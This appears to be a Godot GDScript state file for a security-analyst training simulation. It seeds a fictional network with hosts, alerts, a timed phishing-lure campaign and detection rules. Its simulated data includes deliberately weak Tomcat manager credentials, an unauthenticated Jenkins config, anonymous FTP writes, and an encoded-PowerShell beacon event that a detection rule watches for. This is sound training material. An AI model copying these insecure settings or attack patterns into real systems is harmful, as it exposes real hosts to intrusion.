extends Node

signal files_changed(path: String)
signal chat_changed(channel: String)
signal toast(message: String)
signal evidence_changed
signal career_changed
signal settings_changed
signal session_started
signal shift_ended
signal notifications_changed
signal jobs_changed
signal induction_changed
signal event_log_changed
signal accounts_changed
signal network_changed
signal machines_changed
signal storage_changed
signal mode_changed(mode: String)
signal learning_changed
signal environment_reset

var user_name := "Alex Johnson"
var user_role := "Security Analyst · Tier 1"
var company := "VANTA Security"
var product := "SOC Sentinel"
var machine_name := "WKS-ANALYST-07"
var os_name := "VANTA OS 4.7.2"
var os_build := "Build 26200.4471"
var email := "alex.johnson@vanta.security"
var username := "a.johnson"
var local_ip := "10.20.4.17"
var subnet_mask := "255.255.255.0"
var gateway := "10.20.4.1"
var dns_servers := "10.20.0.10, 10.20.0.11"
var domain := "vanta.local"

var env_vars: Dictionary = {}

var volume := 64
var brightness := 80
var night_light := false
var notifications := true
var display_scale := "100%"

var startup_disabled: Dictionary = {}
var system_processes: Array = []
# Processes the user ended and the priority they asked for, keyed by PID.
var ended_processes: Dictionary = {}
var process_priorities: Dictionary = {}
const PRIORITY_LEVELS := ["Low", "Below normal", "Normal", "Above normal", "High"]
const PRIORITY_WEIGHT := {"Low": 0.5, "Below normal": 0.75, "Normal": 1.0, "Above normal": 1.25, "High": 1.6}
# Bookmarks per document path, so a reader remembers where the reader left off.
var pdf_bookmarks: Dictionary = {}
var services: Array = []
var net_subnets: Array = []
var hosts: Array = []
var alerts: Array = []
var remote_state: Dictionary = {}
var vulnerabilities: Array = []
var packet_capture: Array = []
var event_log: Array = []

var apps: Array = []
var placeholder_apps: Array = []

var notes: Array = []
var note_seq := 0
var calc_history: Array = []
var photo_favorites: Dictionary = {}
var pinned_apps: Array = []
var window_session: Array = []
var recent_files: Array = []

var notification_log: Array = []
var notification_seq := 0
var unread_notifications := 0

var jobs: Array = []

var desktop_names: Array = ["Desktop 1"]
var desktop_index := 0

var induction_steps: Dictionary = {}
var induction_done := false
var induction_dismissed := false

# Startup entries own a real service or background program, so toggling one
# changes what is actually running.
const STARTUP_ITEMS := [
	{"id": "edr", "name": "VANTA Endpoint Sensor", "icon": "shield", "tint": "#5cd79a", "publisher": "VANTA Security", "impact": "High", "service": "VantaEDR", "start": "Automatic"},
	{"id": "vpn", "name": "VANTA VPN Client", "icon": "wifi", "tint": "#4cc9f0", "publisher": "VANTA Security", "impact": "Medium", "service": "VantaVPN", "start": "Automatic"},
	{"id": "agent", "name": "VANTA Agent", "icon": "monitor", "tint": "#8b9dff", "publisher": "VANTA Security", "impact": "Medium", "service": "VantaAgent", "start": "Automatic"},
	{"id": "update", "name": "VANTA Update Agent", "icon": "gear", "tint": "#b2b9c8", "publisher": "VANTA Security", "impact": "Low", "service": "wuauserv", "start": "Manual"},
	{"id": "search", "name": "Windows Search", "icon": "search", "tint": "#b2b9c8", "publisher": "Microsoft Corporation", "impact": "Low", "service": "WSearch", "start": "Automatic"},
]

const JOB_CATALOG := [
	{"id": "endpoint_sync", "title": "Endpoint sync", "detail": "Pull the latest sensor policy from VANTA cloud", "seconds": 18.0},
	{"id": "disk_check", "title": "Disk integrity check", "detail": "Verify system and evidence files", "seconds": 26.0},
	{"id": "log_index", "title": "Log index rebuild", "detail": "Re-index local event logs for the analyzer", "seconds": 12.0},
]

const INDUCTION_STEPS := [
	{"key": "start", "title": "Find everything in the Start menu", "hint": "Open the VANTA logo to search every app, file and web page.", "app": "start"},
	{"key": "portal", "title": "Read the assignment", "hint": "Company Portal holds the client, the scope and your role.", "app": "portal"},
	{"key": "taskboard", "title": "Check the task board", "hint": "Task Board tracks every objective for the engagement.", "app": "taskboard"},
	{"key": "terminal", "title": "Touch the file system", "hint": "Open Terminal and run help. Every app shares one file system.", "app": "terminal"},
	{"key": "report", "title": "See where findings go", "hint": "Report is the document and bundle you deliver to the client.", "app": "report"},
]

var _root: Dictionary = {}

func notify(message: String) -> void:
	_record_notification("", message, "")
	if notifications:
		toast.emit(message)

func push_notification(title: String, body: String, source: String = "") -> void:
	_record_notification(title, body, source)
	if not notifications:
		return
	if title == "":
		toast.emit(body)
	else:
		toast.emit(title + " · " + body)

func _record_notification(title: String, body: String, source: String) -> void:
	notification_seq += 1
	notification_log.push_front({
		"id": notification_seq,
		"title": title,
		"body": body,
		"source": source,
		"when": sim_clock_text(),
	})
	if notification_log.size() > 40:
		notification_log.pop_back()
	unread_notifications = mini(unread_notifications + 1, 99)
	notifications_changed.emit()

func dismiss_notification(id: int) -> void:
	var kept: Array = []
	for raw in notification_log:
		if typeof(raw) == TYPE_DICTIONARY and int((raw as Dictionary).get("id", -1)) == id:
			continue
		kept.append(raw)
	if kept.size() == notification_log.size():
		return
	notification_log = kept
	unread_notifications = mini(unread_notifications, notification_log.size())
	notifications_changed.emit()

func mark_notifications_read() -> void:
	if unread_notifications == 0:
		return
	unread_notifications = 0
	notifications_changed.emit()

func clear_notifications() -> void:
	if notification_log.is_empty() and unread_notifications == 0:
		return
	notification_log = []
	unread_notifications = 0
	notifications_changed.emit()

func start_job(id: String) -> bool:
	for raw in JOB_CATALOG:
		if String(raw["id"]) != id:
			continue
		var kept: Array = []
		for j in jobs:
			if String(j["id"]) != id:
				kept.append(j)
		jobs = kept
		jobs.append({
			"id": id,
			"title": String(raw["title"]),
			"detail": String(raw["detail"]),
			"duration": float(raw["seconds"]),
			"elapsed": 0.0,
			"status": "Running",
		})
		jobs_changed.emit()
		return true
	return false

func job_by_id(id: String) -> Dictionary:
	for j in jobs:
		if String(j["id"]) == id:
			return j
	return {}

func running_jobs() -> Array:
	var out: Array = []
	for j in jobs:
		if String(j["status"]) == "Running":
			out.append(j)
	return out

func job_progress(job: Dictionary) -> float:
	var total := maxf(float(job.get("duration", 1.0)), 0.1)
	return clampf(float(job.get("elapsed", 0.0)) / total, 0.0, 1.0)

func cancel_job(id: String) -> void:
	var job := job_by_id(id)
	if job.is_empty() or String(job["status"]) != "Running":
		return
	job["status"] = "Cancelled"
	jobs_changed.emit()

func clear_completed_jobs() -> void:
	var kept: Array = []
	for j in jobs:
		if String(j["status"]) == "Running":
			kept.append(j)
	if kept.size() == jobs.size():
		return
	jobs = kept
	jobs_changed.emit()

func clear_job(id: String) -> void:
	var kept: Array = []
	for j in jobs:
		if String(j.get("id", "")) != id:
			kept.append(j)
	if kept.size() == jobs.size():
		return
	jobs = kept
	jobs_changed.emit()

func tick_jobs(delta: float) -> void:
	if jobs.is_empty():
		return
	var finished: Array = []
	for j in jobs:
		if String(j["status"]) != "Running":
			continue
		var total := maxf(float(j["duration"]), 0.1)
		var elapsed := minf(float(j["elapsed"]) + delta, total)
		j["elapsed"] = elapsed
		if elapsed >= total:
			j["status"] = "Complete"
			finished.append(j)
	if finished.is_empty():
		return
	for j in finished:
		push_notification(String(j["title"]) + " complete", String(j["detail"]) + " · took " + duration_text(float(j["duration"])), "Background jobs")
	jobs_changed.emit()

func duration_text(seconds: float) -> String:
	var total := maxi(int(round(seconds)), 1)
	if total < 60:
		return "%ds" % total
	return "%dm %02ds" % [total / 60, total % 60]

func induction_step(key: String) -> void:
	if induction_done or induction_steps.has(key):
		return
	var known := false
	for step in INDUCTION_STEPS:
		if String(step["key"]) == key:
			known = true
			break
	if not known:
		return
	induction_steps[key] = true
	if induction_steps.size() >= INDUCTION_STEPS.size():
		induction_done = true
	induction_changed.emit()

func induction_progress() -> int:
	return induction_steps.size()

func induction_total() -> int:
	return INDUCTION_STEPS.size()

func should_show_induction() -> bool:
	if is_learning() or is_sandbox():
		return false
	return session_ready and not induction_done and not induction_dismissed

func dismiss_induction() -> void:
	if induction_dismissed:
		return
	induction_dismissed = true
	induction_changed.emit()

func reopen_induction() -> void:
	induction_dismissed = false
	induction_changed.emit()

func _ready() -> void:
	_build_apps()
	_build_env()
	_build_network()
	_build_cyber()
	_build_career()
	_build_web()
	_build_processes()
	_build_accounts()
	_build_interfaces()
	_build_storage()
	_build_filesystem()
	event_seq = event_log.size()

func _build_env() -> void:
	env_vars = {
		"COMPUTERNAME": machine_name,
		"USERNAME": username,
		"USERDOMAIN": "VANTA",
		"USERPROFILE": "C:\\Users\\" + user_name,
		"OS": "Windows_NT",
		"PROCESSOR_ARCHITECTURE": "AMD64",
		"NUMBER_OF_PROCESSORS": "16",
		"TEMP": "C:\\Users\\" + user_name + "\\AppData\\Local\\Temp",
		"PATH": "C:\\Windows\\System32;C:\\Windows;C:\\Windows\\System32\\WindowsPowerShell\\v1.0;",
		"PSModulePath": "C:\\Users\\" + user_name + "\\Documents\\WindowsPowerShell\\Modules",
	}

func _build_network() -> void:
	if not net_subnets.is_empty():
		return
	net_subnets = [
		{"cidr": "10.20.4.0/24", "name": "Corporate LAN", "gateway": "10.20.4.1", "vlan": 40, "purpose": "Analyst workstations and internal servers"},
		{"cidr": "10.20.8.0/24", "name": "Client DMZ", "gateway": "10.20.8.1", "vlan": 80, "purpose": "Public-facing services for the ACME assessment"},
		{"cidr": "10.20.12.0/24", "name": "VPN Pool", "gateway": "10.20.12.1", "vlan": 120, "purpose": "Remote access clients and the VPN gateway"},
	]
	hosts = [
		_host("10.20.4.1", "gw-core-01", "Network gateway", "VANTA Gateway OS 3.2", "10.20.4.0/24", [
			_port(22, "tcp", "ssh", "OpenSSH 9.6"),
			_port(443, "tcp", "https", "VANTA gateway console"),
			_port(161, "udp", "snmp", "net-snmp 5.9"),
		], ["admin"], [], "Routes traffic between VLANs and enforces the firewall policy."),
		_host("10.20.4.10", "dc-01", "Domain controller", "Windows Server 2022", "10.20.4.0/24", [
			_port(53, "tcp", "dns", "Microsoft DNS 10.0"),
			_port(53, "udp", "dns", "Microsoft DNS 10.0"),
			_port(88, "tcp", "kerberos", "Windows Kerberos"),
			_port(389, "tcp", "ldap", "Active Directory"),
			_port(445, "tcp", "smb", "Windows SMB 10.0"),
			_port(3389, "tcp", "rdp", "Windows RDP", "filtered"),
		], ["Administrator"], [], "Authoritative domain controller for vanta.local. Managed by IT Operations."),
		_host("10.20.4.12", "fs-01", "File server", "Windows Server 2022", "10.20.4.0/24", [
			_port(139, "tcp", "netbios-ssn", "Windows NetBIOS"),
			_port(445, "tcp", "smb", "Windows SMB 10.0"),
			_port(3389, "tcp", "rdp", "Windows RDP", "filtered"),
		], ["SYSTEM"], [], "Stores the shared client folders and engagement evidence."),
		_host(local_ip, machine_name.to_lower(), "Analyst workstation", os_name, "10.20.4.0/24", [
			_port(135, "tcp", "rpc", "Windows RPC"),
			_port(445, "tcp", "smb", "Windows SMB 10.0"),
			_port(3389, "tcp", "rdp", "Windows RDP", "filtered"),
		], [username], [], "Your enrolled workstation. Runs VANTA OS with the endpoint sensor."),
		_host("10.20.4.21", "print-01", "Print server", "Windows Server 2019", "10.20.4.0/24", [
			_port(445, "tcp", "smb", "Windows SMB 10.0"),
			_port(9100, "tcp", "jetdirect", "HP JetDirect"),
		], ["SYSTEM"], [], "Shared office printer queue."),
		_host("10.20.4.31", "acme-app-01", "Application server", "Ubuntu 24.04 LTS", "10.20.4.0/24", [
			_port(22, "tcp", "ssh", "OpenSSH 9.6p1"),
			_port(8080, "tcp", "http-alt", "Apache Tomcat 10.1"),
			_port(8443, "tcp", "https-alt", "Apache Tomcat 10.1"),
		], ["svc_backup", "admin"], [
			_file("/etc/hostname", "acme-app-01\n"),
			_file("/opt/tomcat/conf/tomcat-users.xml", "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<tomcat-users>\n  <role rolename=\"manager-gui\"/>\n  <role rolename=\"manager-script\"/>\n  <user username=\"admin\" password=\"changeme\" roles=\"manager-gui,manager-script\"/>\n  <user username=\"svc_backup\" password=\"Winter-Sunrise-42\" roles=\"manager-script\"/>\n</tomcat-users>\n"),
		], "ACME booking application. The Tomcat manager console is exposed on 8080."),
		_host("10.20.4.33", "acme-db-01", "Database server", "Ubuntu 24.04 LTS", "10.20.4.0/24", [
			_port(22, "tcp", "ssh", "OpenSSH 9.6p1"),
			_port(3306, "tcp", "mysql", "MySQL 8.4.3"),
		], ["svc_backup"], [], "Read replica used by the ACME booking application."),
		_host("10.20.4.44", "acme-cert-01", "Certificate test host", "Ubuntu 24.04 LTS", "10.20.4.0/24", [
			_port(443, "tcp", "https", "nginx 1.26.2 (default certificate)"),
		], ["root"], [
			_file("/etc/nginx/sites-enabled/default", "# ACME staging vhost\nserver {\n    listen 443 ssl default_server;\n    server_name _;\n    ssl_certificate /etc/ssl/certs/ssl-cert-snakeoil.pem;\n}\n"),
		], "Serves the default snakeoil certificate. Flags the expiring certificate the assessment team noted."),
		_host("10.20.4.35", "acme-ci-01", "Build server", "Ubuntu 22.04 LTS", "10.20.4.0/24", [
			_port(22, "tcp", "ssh", "OpenSSH 8.9p1"),
			_port(8080, "tcp", "http-alt", "Jetty 10.0.20 (Jenkins 2.452)"),
			_port(50000, "tcp", "jenkins-agent", "Jenkins Remoting 3.1"),
		], ["jenkins", "build"], [
			_file("/var/jenkins_home/config.xml", "<?xml version='1.1' encoding='UTF-8'?>\n<hudson>\n  <version>2.452</version>\n  <useSecurity>false</useSecurity>\n  <authorizationStrategy class=\"hudson.security.AuthorizationStrategy$Unsecured\"/>\n  <slaveAgentPort>50000</slaveAgentPort>\n</hudson>\n"),
			_file("/var/jenkins_home/jobs/acme-booking/config.xml", "<project>\n  <description>Builds and deploys the ACME booking application.</description>\n  <scm class=\"hudson.scm.NullSCM\"/>\n  <builders>\n    <hudson.tasks.Shell>\n      <command>scp target/booking.war deploy@acme-app-01:/opt/tomcat/webapps/</command>\n    </hudson.tasks.Shell>\n  </builders>\n</project>\n"),
		], "Builds and deploys the ACME booking application. The Jenkins controller has no authentication configured and deploys straight to acme-app-01."),
		_host("10.20.4.36", "acme-wiki-01", "Documentation server", "Ubuntu 22.04 LTS", "10.20.4.0/24", [
			_port(22, "tcp", "ssh", "OpenSSH 8.9p1"),
			_port(80, "tcp", "http", "nginx 1.24.0 (proxy)"),
			_port(8090, "tcp", "http-alt", "Atlassian Confluence 7.19.6"),
		], ["confluence"], [
			_file("/var/atlassian/application-data/confluence/confluence.cfg.xml", "<confluence-configuration>\n  <buildNumber>8703</buildNumber>\n  <version>7.19.6</version>\n  <database-type>postgresql</database-type>\n</confluence-configuration>\n"),
		], "Hosts the internal engineering wiki. The Confluence version is two years behind the vendor support line."),
		_host("10.20.8.5", "dmz-fw-01", "DMZ firewall", "VANTA Gateway OS 3.2", "10.20.8.0/24", [
			_port(22, "tcp", "ssh", "OpenSSH 9.6"),
			_port(443, "tcp", "https", "VANTA firewall console"),
		], ["admin"], [], "Perimeter firewall in front of the ACME services."),
		_host("10.20.8.10", "acme-web-01", "Web server", "Ubuntu 24.04 LTS", "10.20.8.0/24", [
			_port(80, "tcp", "http", "nginx 1.26.2"),
			_port(443, "tcp", "https", "nginx 1.26.2"),
		], ["www-data"], [
			_file("/var/www/html/index.html", "<!doctype html>\n<title>ACME Corporation</title>\n<h1>ACME Corporation</h1>\n<p>Building the future, one booking at a time.</p>\n"),
		], "Public ACME website. This is the system named in the assessment scope."),
		_host("10.20.8.20", "acme-mail-01", "Mail server", "Ubuntu 24.04 LTS", "10.20.8.0/24", [
			_port(25, "tcp", "smtp", "Postfix 3.8"),
			_port(587, "tcp", "submission", "Postfix 3.8"),
			_port(993, "tcp", "imaps", "Dovecot 2.3"),
		], ["postfix"], [], "Handles mail for acme.example."),
		_host("10.20.8.15", "acme-ftp-01", "Legacy file transfer", "Windows Server 2016", "10.20.8.0/24", [
			_port(21, "tcp", "ftp", "Microsoft ftpd 10.0"),
			_port(3389, "tcp", "rdp", "Windows RDP", "filtered"),
		], ["ftpuser"], [
			_file("C:\\inetpub\\ftproot\\README.txt", "Drop files for the booking platform migration here.\r\nThis share is temporary and will be removed after the December cut-over.\r\n"),
		], "Legacy FTP share kept alive for a migration that finished in 2025. Reads and writes are allowed without authentication."),
		_host("10.20.12.14", "vpn-gw-01", "VPN gateway", "VANTA Gateway OS 3.2", "10.20.12.0/24", [
			_port(443, "tcp", "https", "OpenVPN 2.6"),
		], ["admin"], [], "Remote access concentrator used by staff working off-site."),
	]
	_merge_custom_hosts()
	alerts = [
		_alert("10:36:12", "Unauthenticated Jenkins Access", "High", "198.51.100.25", "10.20.4.35", "New"),
		_alert("10:35:02", "Anonymous FTP Write", "High", "203.0.113.45", "10.20.8.15", "Investigating"),
		_alert("10:34:18", "Outdated Confluence Probe", "Medium", "198.51.100.25", "10.20.4.36", "New"),
		_alert("10:33:40", "Deployment Outside Change Window", "Low", "10.20.4.35", "10.20.4.31", "New"),
		_alert("10:32:45", "Brute Force Login Attempt", "Critical", "203.0.113.45", "10.20.4.31", "New"),
		_alert("10:31:12", "Malware Detected", "High", "198.51.100.25", local_ip, "New"),
		_alert("10:30:05", "Phishing URL Detected", "Medium", "203.0.113.78", "10.20.4.10", "Investigating"),
		_alert("10:29:47", "Unusual Data Transfer", "High", local_ip, "203.0.113.200", "Investigating"),
		_alert("10:28:33", "Exploit Attempt Blocked", "Critical", "198.51.100.23", "10.20.8.10", "Blocked"),
		_alert("10:24:10", "Malware Callback Blocked", "Critical", "185.220.101.45", local_ip, "Blocked"),
		_alert("10:18:02", "Suspicious DNS Query", "Medium", "192.0.2.88", "10.20.4.12", "Investigating"),
		_alert("10:05:41", "Failed SMB Authentication", "High", local_ip, "10.20.4.12", "Investigating"),
		_alert("09:52:18", "Certificate Expiry Warning", "Low", "10.20.4.44", "10.20.4.44", "New"),
		_alert("09:44:03", "Port Scan Detected", "Medium", "203.0.113.45", "10.20.8.5", "Blocked"),
		_alert("09:31:27", "Suspicious PowerShell Execution", "High", local_ip, local_ip, "Investigating"),
		_alert("09:12:55", "New Admin Account Created", "Medium", "10.20.4.31", "10.20.4.10", "Investigating"),
		_alert("08:58:34", "Impossible Travel Sign-in", "Low", "203.0.113.78", "10.20.12.14", "New"),
		_alert("08:41:19", "Repeated 404 on Admin Path", "Low", "198.51.100.25", "10.20.8.10", "Investigating"),
		_alert("Yesterday 22:17:44", "Outbound Connection to Known C2", "Critical", local_ip, "185.220.101.45", "Blocked"),
		_alert("Yesterday 21:36:08", "Sign-in from New Device", "Low", local_ip, "10.20.4.10", "New"),
		_alert("Yesterday 19:02:51", "Privilege Escalation Attempt", "High", "10.20.4.31", "10.20.4.10", "Investigating"),
		_alert("Yesterday 16:48:02", "Large Outbound Transfer", "Medium", "10.20.4.12", "203.0.113.200", "Investigating"),
		_alert("Yesterday 14:12:37", "Malware Quarantined", "High", local_ip, local_ip, "Blocked"),
		_alert("Yesterday 11:27:09", "Reconnaissance Scan", "Low", "192.0.2.88", "10.20.8.5", "Blocked"),
	]
	# A pack may carry the whole topology in content/engagements/<id>.json. The
	# seeded build above stays as the fallback, so a pack with no scenario file
	# (or a partial one) still lands in a playable machine.
	var scenario := EngagementCatalog.scenario(engagement_id)
	if scenario.has("networks"):
		net_subnets = scenario["networks"]
	if scenario.has("hosts"):
		hosts = scenario["hosts"]
		_merge_custom_hosts()
	if scenario.has("alerts"):
		alerts = scenario["alerts"]
	_index_alerts()

func _merge_custom_hosts() -> void:
	for raw in custom_hosts:
		var entry: Dictionary = raw
		var ip := String(entry.get("ip", ""))
		if ip != "" and host_by_ip(ip).is_empty():
			hosts.append(entry.duplicate(true))

func is_custom_host(ip: String) -> bool:
	for raw in custom_hosts:
		if String((raw as Dictionary).get("ip", "")) == ip:
			return true
	return false

# Sandbox can grow the asset list: a host added here is a real simulated
# computer, with its own files, accounts, ports and remote desktop.
func create_sandbox_host(hostname: String, role: String, os_choice: String, subnet: String, requested_ip: String) -> String:
	if not is_sandbox():
		return "Machines can only be created in Sandbox Mode."
	var clean := hostname.strip_edges().to_lower().replace(" ", "-")
	if clean == "":
		return "A machine needs a hostname."
	for raw in hosts:
		if String((raw as Dictionary).get("hostname", "")).to_lower() == clean:
			return "A machine named " + clean + " is already in the asset list."
	var net := subnet if subnet != "" else "10.20.4.0/24"
	var ip := requested_ip.strip_edges()
	if ip == "":
		ip = _next_sandbox_ip(net)
	if not valid_ipv4(ip):
		return "That is not a valid IPv4 address."
	if not host_by_ip(ip).is_empty():
		return "Another machine already uses " + ip + "."
	var ports := [
		_port(22, "tcp", "ssh", "OpenSSH 9.6"),
		_port(80, "tcp", "http", "nginx 1.26"),
	]
	var entry := _host(ip, clean, role.strip_edges() if role.strip_edges() != "" else "Sandbox machine", os_choice if os_choice != "" else "Ubuntu 24.04 LTS", net, ports, ["admin"], [], "Created in Sandbox Mode.")
	custom_hosts.append(entry.duplicate(true))
	hosts.append(entry)
	machines_changed.emit()
	log_event("System", 7045, "Information", clean, "A new machine was added to the asset list at " + ip + ".", true)
	return ""

func _next_sandbox_ip(subnet: String) -> String:
	var base := subnet.get_slice(".", 0) + "." + subnet.get_slice(".", 1) + "." + subnet.get_slice(".", 2) + "."
	for octet in range(60, 250):
		var candidate := base + str(octet)
		if host_by_ip(candidate).is_empty():
			return candidate
	return ""

func remove_sandbox_host(ip: String) -> bool:
	if not is_sandbox():
		return false
	var kept: Array = []
	var found := false
	for raw in custom_hosts:
		if String((raw as Dictionary).get("ip", "")) == ip:
			found = true
			continue
		kept.append(raw)
	if not found:
		return false
	custom_hosts = kept
	var live: Array = []
	for raw in hosts:
		if String((raw as Dictionary).get("ip", "")) != ip:
			live.append(raw)
	hosts = live
	disconnect_machine(ip, true)
	machine_overrides.erase(ip)
	remote_state.erase(ip)
	machines_changed.emit()
	return true

func _host(ip: String, hostname: String, role: String, os: String, subnet: String, ports: Array, users: Array, files: Array, notes: String) -> Dictionary:
	var octet := int(ip.get_slice(".", 2))
	return {
		"ip": ip,
		"hostname": hostname,
		"fqdn": hostname + "." + domain,
		"role": role,
		"os": os,
		"subnet": subnet,
		"state": "online",
		"ttl": 128 if subnet == "10.20.8.0/24" else 64,
		"latency": 1 + octet % 4,
		"ports": ports,
		"users": users,
		"files": files,
		"notes": notes,
	}

func _port(port: int, protocol: String, service: String, version: String, state: String = "open") -> Dictionary:
	return {"port": port, "protocol": protocol, "service": service, "version": version, "state": state}

func _file(path: String, content: String) -> Dictionary:
	return {"path": path, "content": content}

func _alert(time: String, title: String, severity: String, source: String, destination: String, status: String) -> Dictionary:
	return {"time": time, "title": title, "severity": severity, "source": source, "destination": destination, "status": status}

func host_by_ip(ip: String) -> Dictionary:
	var target := ip.strip_edges()
	for h in hosts:
		if String(h["ip"]) == target:
			return h
	return {}

func host_by_name(name: String) -> Dictionary:
	var needle := name.strip_edges().to_lower()
	if needle == "":
		return {}
	for h in hosts:
		if String(h["hostname"]).to_lower() == needle or String(h["fqdn"]).to_lower() == needle:
			return h
	return {}

func resolve_host(query: String) -> Dictionary:
	var text := query.strip_edges()
	var lower := text.to_lower()
	if lower == "":
		return {}
	if lower == "localhost" or lower == "127.0.0.1":
		return host_by_ip(local_ip)
	var by_ip := host_by_ip(text)
	if not by_ip.is_empty():
		return by_ip
	return host_by_name(lower)

func hosts_on(subnet: String) -> Array:
	var out: Array = []
	for h in hosts:
		if String(h["subnet"]) == subnet:
			out.append(h)
	return out

func open_ports(ip: String) -> Array:
	var h := host_by_ip(ip)
	if h.is_empty():
		return []
	var out: Array = []
	for p in h["ports"]:
		if String(p["state"]) == "open":
			out.append(p)
	return out

func port_summary(ip: String) -> String:
	var parts: Array = []
	for p in open_ports(ip):
		var text := str(p["port"])
		if String(p["protocol"]) == "udp":
			text += "/udp"
		parts.append(text)
	return "none" if parts.is_empty() else " ".join(PackedStringArray(parts))

func alert_stats() -> Dictionary:
	var out := {"total": 0, "critical": 0, "high": 0, "medium": 0, "low": 0}
	for a in alerts:
		out["total"] = int(out["total"]) + 1
		var key := String(a["severity"]).to_lower()
		if out.has(key):
			out[key] = int(out[key]) + 1
	return out

func open_incidents() -> int:
	var count := 0
	for a in alerts:
		if String(a["status"]) != "Closed":
			count += 1
	return count

func blocked_threats() -> int:
	var count := 0
	for a in alerts:
		if String(a["status"]) == "Blocked":
			count += 1
	return count

func recent_alerts(limit: int = 5) -> Array:
	return alerts.slice(0, mini(limit, alerts.size()))

# --- Alert triage, containment and finding validation ---------------------
# The queue is derived from the engagement, but what the analyst did to it is
# session state: triage, ownership, blocked addresses and isolated hosts are
# saved by id so a reloaded shift keeps the work.
const ALERT_STATUSES := ["New", "Investigating", "Closed", "Blocked"]
var alert_status: Dictionary = {}
var alert_owner: Dictionary = {}
var blocked_ips: Array = []
var isolated_hosts: Array = []
var containment_log: Array = []
var vuln_checks: Dictionary = {}

# --- Time-based campaign ------------------------------------------------
# One lure arrives at 11:00. If nobody warns the team or blocks the
# indicator, a staff member opens it at 12:30 and a host starts beaconing.
var campaign: Dictionary = {}

func _campaign_handled() -> bool:
	return bool(campaign.get("handled", false))

# The campaign timeline and its lure are pack data: a different engagement
# can send a different mail at a different time, or none at all.
func campaign_plan() -> Dictionary:
	var plan: Dictionary = pack_value("campaign", {})
	return plan

func advance_campaign() -> void:
	if not session_ready:
		return
	_build_company()
	var plan := campaign_plan()
	var lure_at := float(plan.get("lure_minutes", 120))
	var click_at := float(plan.get("click_minutes", 210))
	if not bool(campaign.get("sent", false)) and shift_minutes >= lure_at:
		campaign["sent"] = true
		var lure: Dictionary = plan.get("lure", {})
		var sender := String(lure.get("from", "ACME Billing"))
		var address := String(lure.get("address", "billing@acme-invoices.example"))
		var subject := String(lure.get("subject", "Invoice #88213 is overdue — action required"))
		var body := String(lure.get("body", "A second reminder about invoice #88213 (£2,480.00). Confirm the payment details within 24 hours or the account is suspended.\n\nhttp://acme-invoices.example/secure/pay\n\nACME Billing"))
		var relay := String(lure.get("relay", "acme-mail-01"))
		mail.push_front({
			"id": "m-lure-live",
			"from": sender,
			"address": address,
			"subject": subject,
			"when": sim_clock_text(),
			"unread": true,
			"body": body,
			"attachments": [],
		})
		log_event("Mail", 1010, "Warning", relay, "Inbound message from " + address + " delivered to the analyst mailbox.")
		push_notification("New mail", subject, "Mail")
	if bool(campaign.get("clicked", false)) or _campaign_handled():
		return
	if bool(campaign.get("sent", false)) and shift_minutes >= click_at:
		campaign["clicked"] = true
		var target := String(plan.get("clicked_host", "acme-app-01"))
		var callback := String(plan.get("callback_ip", "185.220.101.45"))
		var domain := String(plan.get("callback_domain", "update-checker.example"))
		var target_ip := String(host_by_name(target).get("ip", "10.20.4.31"))
		log_event("Security", 4688, "Critical", target, "A staff member opened the invoice lure; powershell.exe -nop -enc started on " + target + ".", true)
		record_traffic(target_ip, callback, "TLS", "Client Hello (SNI: " + domain + ") · beacon every 60 s", 0, 443)
		alerts.push_front(_alert(sim_clock_text(), "Invoice Lure Opened on " + target, "Critical", target_ip, callback, "New"))
		_index_alerts()
		push_notification("Critical · lure opened", target + " is beaconing to " + callback + ". Contain it from SOC Sentinel.", "SOC Sentinel")

func _index_alerts() -> void:
	for i in range(alerts.size()):
		var a: Dictionary = alerts[i]
		var id := "AL-%02d" % (i + 1)
		a["id"] = id
		if alert_status.has(id):
			a["status"] = String(alert_status[id])
		a["owner"] = String(alert_owner.get(id, ""))

# --- Detection rules ----------------------------------------------------
# A rule is a small test over the event log: a source, an event id, an optional
# text match, and a threshold inside a window. Only events appended during the
# session count, so a seeded log never fires a rule on its own. Tuning is real:
# a loose rule fires on noise and a tight one stays quiet below its threshold.
const SEVERITIES := ["Low", "Medium", "High", "Critical"]
const DETECTION_DEFS := [
	{"id": "dr-logon", "name": "Failed logon spike", "source": "Security", "event_id": 4625, "match": "", "threshold": 3, "window": 30, "severity": "High"},
	{"id": "dr-powershell", "name": "PowerShell process started", "source": "Security", "event_id": 4688, "match": "powershell", "threshold": 1, "window": 10, "severity": "Critical"},
	{"id": "dr-c2", "name": "Endpoint sensor sees command and control", "source": "EDR", "event_id": 4104, "match": "", "threshold": 1, "window": 10, "severity": "Critical"},
	{"id": "dr-firewall", "name": "Repeated firewall denials", "source": "Firewall", "event_id": 5157, "match": "denied", "threshold": 4, "window": 60, "severity": "Medium"},
]
var detection_rules: Array = []

func _build_detection() -> void:
	if not detection_rules.is_empty():
		return
	for raw in DETECTION_DEFS:
		var rule: Dictionary = (raw as Dictionary).duplicate(true)
		rule["enabled"] = true
		rule["suppressed"] = false
		rule["fired"] = false
		rule["stamps"] = []
		detection_rules.append(rule)

func detection_rule_rows() -> Array:
	_build_detection()
	var out: Array = []
	for raw in detection_rules:
		var rule: Dictionary = raw
		var row: Dictionary = rule.duplicate(true)
		row["matches"] = test_detection_rule(String(rule["id"]))
		out.append(row)
	return out

func detection_rule(id: String) -> Dictionary:
	_build_detection()
	for raw in detection_rules:
		if String((raw as Dictionary).get("id", "")) == id:
			return raw
	return {}

func detection_fired_count() -> int:
	_build_detection()
	var count := 0
	for raw in detection_rules:
		if bool((raw as Dictionary).get("fired", false)):
			count += 1
	return count

# The SOC page edits one field at a time; unknown keys are refused so a typo
# cannot leave a rule half-changed.
func set_detection_rule(id: String, patch: Dictionary) -> bool:
	var rule := detection_rule(id)
	if rule.is_empty() or patch.is_empty():
		return false
	for raw_key in patch.keys():
		var key := String(raw_key)
		if not ["enabled", "suppressed", "threshold", "window", "severity"].has(key):
			return false
	if patch.has("enabled"):
		rule["enabled"] = bool(patch["enabled"])
	if patch.has("suppressed"):
		rule["suppressed"] = bool(patch["suppressed"])
	if patch.has("threshold"):
		rule["threshold"] = clampi(int(patch["threshold"]), 1, 50)
	if patch.has("window"):
		rule["window"] = clampi(int(patch["window"]), 1, 480)
	if patch.has("severity"):
		var severity := String(patch["severity"])
		if not SEVERITIES.has(severity):
			return false
		rule["severity"] = severity
	return true

# Re-arm after a fire, so the analyst can prove the same rule again.
func rearm_detection_rule(id: String) -> bool:
	var rule := detection_rule(id)
	if rule.is_empty():
		return false
	rule["fired"] = false
	rule["stamps"] = []
	return true

